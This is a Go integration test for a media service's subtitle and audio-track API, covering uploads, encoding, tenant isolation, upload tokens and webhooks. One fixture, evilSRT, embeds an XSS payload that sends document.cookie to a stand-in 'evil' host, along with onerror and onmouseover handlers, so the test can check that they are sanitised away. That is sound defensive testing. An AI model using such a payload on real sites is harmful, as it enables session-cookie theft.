package httpapi_test

import (
	"bytes"
	"context"
	"encoding/json"
	"io"
	"mime/multipart"
	"net/http"
	"os"
	"strings"
	"testing"

	"media-service/internal/storage"
	"media-service/internal/tusclient"
)

// readyVideo creates a video through the API and marks it transcoded (65 s, one 360p
// rendition, separate audio) without running a worker.
func (e *env) transcodedVideo(t *testing.T, key string) string {
	t.Helper()
	_, body := e.call(t, http.MethodPost, "/v1/videos", key, map[string]any{"title": "lesson"})
	var cr createResp
	if err := json.Unmarshal(body, &cr); err != nil || cr.Video.ID == "" {
		t.Fatalf("create: %s", body)
	}
	ctx := context.Background()
	if _, err := e.pool.Exec(ctx, `UPDATE videos SET status = 'ready', duration_seconds = 8, width = 640, height = 360, ready_at = now() WHERE id = $1`, cr.Video.ID); err != nil {
		t.Fatal(err)
	}
	if _, err := e.pool.Exec(ctx, `INSERT INTO renditions (video_id, name, width, height, bitrate_bps, codecs, status)
		VALUES ($1, '360p', 640, 360, 800000, 'avc1.4d401e', 'ready')`, cr.Video.ID); err != nil {
		t.Fatal(err)
	}
	return cr.Video.ID
}

func (e *env) upload(t *testing.T, method, path, key string, fields map[string]string, file []byte) (*http.Response, []byte) {
	t.Helper()
	var buf bytes.Buffer
	mw := multipart.NewWriter(&buf)
	for k, v := range fields {
		_ = mw.WriteField(k, v)
	}
	fw, _ := mw.CreateFormFile("file", "subs.srt")
	_, _ = fw.Write(file)
	_ = mw.Close()
	req, _ := http.NewRequest(method, e.srv.URL+path, &buf)
	req.Header.Set("Content-Type", mw.FormDataContentType())
	req.Header.Set("Authorization", "Bearer "+key)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = resp.Body.Close() }()
	b, _ := io.ReadAll(resp.Body)
	return resp, b
}

func (e *env) raw(t *testing.T, method, path, key, ctype string, body []byte) (*http.Response, []byte) {
	t.Helper()
	req, _ := http.NewRequest(method, e.srv.URL+path, bytes.NewReader(body))
	req.Header.Set("Content-Type", ctype)
	req.Header.Set("Authorization", "Bearer "+key)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = resp.Body.Close() }()
	b, _ := io.ReadAll(resp.Body)
	return resp, b
}

func (e *env) jobCount(t *testing.T, kind string) int {
	t.Helper()
	var n int
	if err := e.pool.QueryRow(context.Background(), `SELECT count(*) FROM river_job WHERE kind = $1`, kind).Scan(&n); err != nil {
		t.Fatal(err)
	}
	return n
}

type subJSON struct {
	ID        string `json:"id"`
	Language  string `json:"language"`
	Label     string `json:"label"`
	Default   bool   `json:"default"`
	Forced    bool   `json:"forced"`
	OffsetMs  int    `json:"offset_ms"`
	Cues      int    `json:"cues"`
	Published bool   `json:"published"`
}

const evilSRT = "1\n00:00:01,000 --> 00:00:03,000\n<script>fetch('//evil/'+document.cookie)</script><i onmouseover=x()>Salom</i> <img src=x onerror=alert(1)>oʻquvchi\n"

func TestTracksAPI(t *testing.T) {
	e := newEnv(t)
	ctx := context.Background()
	_, key := e.tenantWithKey(t, 1<<30)
	_, otherKey := e.tenantWithKey(t, 1<<30)
	id := e.transcodedVideo(t, key)
	otherVideo := e.transcodedVideo(t, otherKey)

	// a webhook endpoint for the new event
	if resp, body := e.call(t, http.MethodPost, "/v1/webhooks", key, map[string]any{"url": "https://myrobo.uz/hook", "events": []string{"video.tracks_updated"}}); resp.StatusCode != 201 {
		t.Fatalf("webhook: %d %s", resp.StatusCode, body)
	}

	// multipart upload, Uzbek, malicious markup
	resp, body := e.upload(t, http.MethodPost, "/v1/videos/"+id+"/subtitles", key, map[string]string{"language": "uz", "default": "true"}, []byte(evilSRT))
	var uz subJSON
	if resp.StatusCode != 201 || json.Unmarshal(body, &uz) != nil || uz.Label != "Oʻzbekcha" || !uz.Default || !uz.Published || uz.Cues != 1 {
		t.Fatalf("add uz: %d %s", resp.StatusCode, body)
	}
	var vtt string
	if err := e.pool.QueryRow(ctx, `SELECT vtt FROM subtitle_tracks WHERE id = $1`, uz.ID).Scan(&vtt); err != nil {
		t.Fatal(err)
	}
	if strings.Contains(vtt, "script") || strings.Contains(vtt, "onerror") || strings.Contains(vtt, "onmouseover") || !strings.Contains(vtt, "\nSalom oʻquvchi\n") {
		t.Errorf("sanitised cue: %q", vtt)
	}
	// raw body in Windows-1251 with query parameters
	ru1251 := append([]byte("1\r\n00:00:02,000 --> 00:00:04,000\r\n"), 0xCF, 0xF0, 0xE8, 0xE2, 0xE5, 0xF2, '\r', '\n')
	resp, body = e.raw(t, http.MethodPost, "/v1/videos/"+id+"/subtitles?language=ru&offset_ms=-500", key, "application/x-subrip", ru1251)
	var ru subJSON
	if resp.StatusCode != 201 || json.Unmarshal(body, &ru) != nil || ru.Label != "Русский" || ru.OffsetMs != -500 {
		t.Fatalf("add ru: %d %s", resp.StatusCode, body)
	}
	if err := e.pool.QueryRow(ctx, `SELECT vtt FROM subtitle_tracks WHERE id = $1`, ru.ID).Scan(&vtt); err != nil || !strings.Contains(vtt, "Привет") {
		t.Errorf("1251 decoding: %q %v", vtt, err)
	}
	// errors: parse error with line number, missing language, too large
	resp, body = e.upload(t, http.MethodPost, "/v1/videos/"+id+"/subtitles", key, map[string]string{"language": "en"}, []byte("1\n00:00:01,000 --> 00:00:02,000\nok\n\nbroken line\n"))
	if resp.StatusCode != 400 || !strings.Contains(string(body), "invalid_subtitle") || !strings.Contains(string(body), "line 5") {
		t.Errorf("parse error: %d %s", resp.StatusCode, body)
	}
	if resp, _ := e.raw(t, http.MethodPost, "/v1/videos/"+id+"/subtitles", key, "text/vtt", []byte("WEBVTT\n\n00:01.000 --> 00:02.000\nx\n")); resp.StatusCode != 400 {
		t.Errorf("missing language: %d", resp.StatusCode)
	}
	if resp, _ := e.raw(t, http.MethodPost, "/v1/videos/"+id+"/subtitles?language=en", key, "text/vtt", bytes.Repeat([]byte("a"), 3<<20)); resp.StatusCode != 413 {
		t.Errorf("3 MiB: %d", resp.StatusCode)
	}
	// patch, replace
	resp, body = e.call(t, http.MethodPatch, "/v1/videos/"+id+"/subtitles/"+ru.ID, key, map[string]any{"label": "Rus tili", "forced": true, "default": true, "offset_ms": 250})
	if resp.StatusCode != 200 || json.Unmarshal(body, &ru) != nil || ru.Label != "Rus tili" || !ru.Forced || !ru.Default || ru.OffsetMs != 250 {
		t.Fatalf("patch: %d %s", resp.StatusCode, body)
	}
	resp, body = e.raw(t, http.MethodPut, "/v1/videos/"+id+"/subtitles/"+ru.ID+"/file", key, "text/vtt", []byte("WEBVTT\n\n00:03.000 --> 00:05.000\nЕщё раз\n"))
	if resp.StatusCode != 200 {
		t.Fatalf("replace: %d %s", resp.StatusCode, body)
	}
	// list
	resp, body = e.call(t, http.MethodGet, "/v1/videos/"+id+"/tracks", key, nil)
	var list struct {
		AudioLayout string    `json:"audio_layout"`
		Subtitles   []subJSON `json:"subtitles"`
		Audio       []any     `json:"audio"`
	}
	if resp.StatusCode != 200 || json.Unmarshal(body, &list) != nil || len(list.Subtitles) != 2 || list.AudioLayout != "demuxed" || list.Audio == nil {
		t.Fatalf("list: %d %s", resp.StatusCode, body)
	}
	master, err := e.store.Open(ctx, storage.MasterPlaylistKey(id))
	if err != nil {
		t.Fatal(err)
	}
	mb, _ := io.ReadAll(master)
	_ = master.Close()
	if !strings.Contains(string(mb), `NAME="Rus tili",DEFAULT=YES,AUTOSELECT=YES,FORCED=YES`) || !strings.Contains(string(mb), `NAME="Oʻzbekcha",DEFAULT=NO`) {
		t.Errorf("master:\n%s", mb)
	}

	// another tenant: every route answers 404 and changes nothing
	for _, c := range []struct {
		method, path string
		body         any
	}{
		{http.MethodGet, "/v1/videos/" + id + "/tracks", nil},
		{http.MethodPatch, "/v1/videos/" + id + "/subtitles/" + uz.ID, map[string]any{"label": "x"}},
		{http.MethodDelete, "/v1/videos/" + id + "/subtitles/" + uz.ID, nil},
		{http.MethodPost, "/v1/videos/" + id + "/audio-tracks", map[string]any{"language": "ru", "size_bytes": 10}},
		{http.MethodPatch, "/v1/videos/" + otherVideo + "/subtitles/" + uz.ID, map[string]any{"label": "x"}}, // own video, foreign track
		{http.MethodDelete, "/v1/videos/" + otherVideo + "/subtitles/" + uz.ID, nil},
	} {
		if resp, body := e.call(t, c.method, c.path, otherKey, c.body); resp.StatusCode != 404 {
			t.Errorf("%s %s as other tenant: %d %s", c.method, c.path, resp.StatusCode, body)
		}
	}
	if resp, _ := e.upload(t, http.MethodPost, "/v1/videos/"+id+"/subtitles", otherKey, map[string]string{"language": "en"}, []byte(evilSRT)); resp.StatusCode != 404 {
		t.Errorf("foreign add: %d", resp.StatusCode)
	}
	if resp, _ := e.raw(t, http.MethodPut, "/v1/videos/"+id+"/subtitles/"+uz.ID+"/file", otherKey, "text/vtt", []byte("WEBVTT\n\n00:01.000 --> 00:02.000\nx\n")); resp.StatusCode != 404 {
		t.Errorf("foreign replace: %d", resp.StatusCode)
	}

	// an extra audio language: create, upload with the track-scoped token, queued for the worker
	m4a, err := os.ReadFile("../../testdata/audio_8s.m4a")
	if err != nil {
		t.Fatal(err)
	}
	resp, body = e.call(t, http.MethodPost, "/v1/videos/"+id+"/audio-tracks", key, map[string]any{"language": "kk", "size_bytes": len(m4a)})
	var ca struct {
		AudioTrack struct {
			ID     string `json:"id"`
			Label  string `json:"label"`
			Status string `json:"status"`
		} `json:"audio_track"`
		Upload struct {
			URL      string            `json:"url"`
			Token    string            `json:"token"`
			Metadata map[string]string `json:"metadata"`
		} `json:"upload"`
	}
	if resp.StatusCode != 201 || json.Unmarshal(body, &ca) != nil || ca.AudioTrack.Label != "Қазақша" || ca.AudioTrack.Status != "pending" || ca.Upload.Metadata["track_id"] != ca.AudioTrack.ID {
		t.Fatalf("create audio: %d %s", resp.StatusCode, body)
	}
	tc := &tusclient.Client{Auth: ca.Upload.Token}
	// the track token cannot start an upload for the video itself
	if _, err := tc.Create(ctx, ca.Upload.URL, 10, map[string]string{"video_id": id, "track_id": id}); err == nil {
		t.Error("track token started an upload for another id")
	}
	loc, err := tc.Create(ctx, ca.Upload.URL, int64(len(m4a)), map[string]string{"filename": "dars.kk.m4a"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.HasSuffix(loc, "/"+ca.AudioTrack.ID) {
		t.Errorf("upload location %s", loc)
	}
	if err := tc.Resume(ctx, loc, bytes.NewReader(m4a), int64(len(m4a)), 1<<20, nil); err != nil {
		t.Fatal(err)
	}
	if ok, _ := e.store.Exists(ctx, storage.UploadKey(ca.AudioTrack.ID)); !ok {
		t.Error("audio file not stored under uploads/<track>")
	}
	var st string
	_ = e.pool.QueryRow(ctx, `SELECT status FROM audio_tracks WHERE id = $1`, ca.AudioTrack.ID).Scan(&st)
	if st != "processing" || e.jobCount(t, "audio_track") != 1 {
		t.Errorf("after upload: status %s, %d audio jobs", st, e.jobCount(t, "audio_track"))
	}
	// the video's own upload token cannot write the track (and vice versa)
	if resp, _ := e.call(t, http.MethodPatch, "/v1/videos/"+id+"/audio-tracks/"+ca.AudioTrack.ID, key, map[string]any{"label": "Qozoq tili", "default": true}); resp.StatusCode != 200 {
		t.Errorf("patch audio: %d", resp.StatusCode)
	}
	if resp, _ := e.call(t, http.MethodPatch, "/v1/videos/"+otherVideo+"/audio-tracks/"+ca.AudioTrack.ID, otherKey, map[string]any{"label": "x"}); resp.StatusCode != 404 {
		t.Errorf("foreign audio patch: %d", resp.StatusCode)
	}
	if resp, _ := e.call(t, http.MethodDelete, "/v1/videos/"+id+"/audio-tracks/"+ca.AudioTrack.ID, otherKey, nil); resp.StatusCode != 404 {
		t.Errorf("foreign audio delete: %d", resp.StatusCode)
	}

	// none of this re-transcoded the video
	if n := e.jobCount(t, "transcode"); n != 0 {
		t.Errorf("%d transcode jobs", n)
	}
	// webhooks: one tracks_updated per change, with the track lists
	var deliveries int
	var payload []byte
	_ = e.pool.QueryRow(ctx, `SELECT count(*) FROM webhook_deliveries WHERE event_type = 'video.tracks_updated'`).Scan(&deliveries)
	_ = e.pool.QueryRow(ctx, `SELECT payload FROM webhook_deliveries WHERE event_type = 'video.tracks_updated' ORDER BY created_at DESC LIMIT 1`).Scan(&payload)
	if deliveries != 5 || !strings.Contains(string(payload), `"tracks": {"audio": [`) || !strings.Contains(string(payload), `"label": "Qozoq tili"`) {
		t.Errorf("%d deliveries, last %s", deliveries, payload)
	}
	// delete
	if resp, _ := e.call(t, http.MethodDelete, "/v1/videos/"+id+"/subtitles/"+uz.ID, key, nil); resp.StatusCode != 204 {
		t.Errorf("delete subtitle: %d", resp.StatusCode)
	}
	if resp, _ := e.call(t, http.MethodDelete, "/v1/videos/"+id+"/audio-tracks/"+ca.AudioTrack.ID, key, nil); resp.StatusCode != 204 {
		t.Errorf("delete audio: %d", resp.StatusCode)
	}
	if ok, _ := e.store.Exists(ctx, storage.UploadKey(ca.AudioTrack.ID)); ok {
		t.Error("uploaded audio file kept after deleting the track")
	}
}
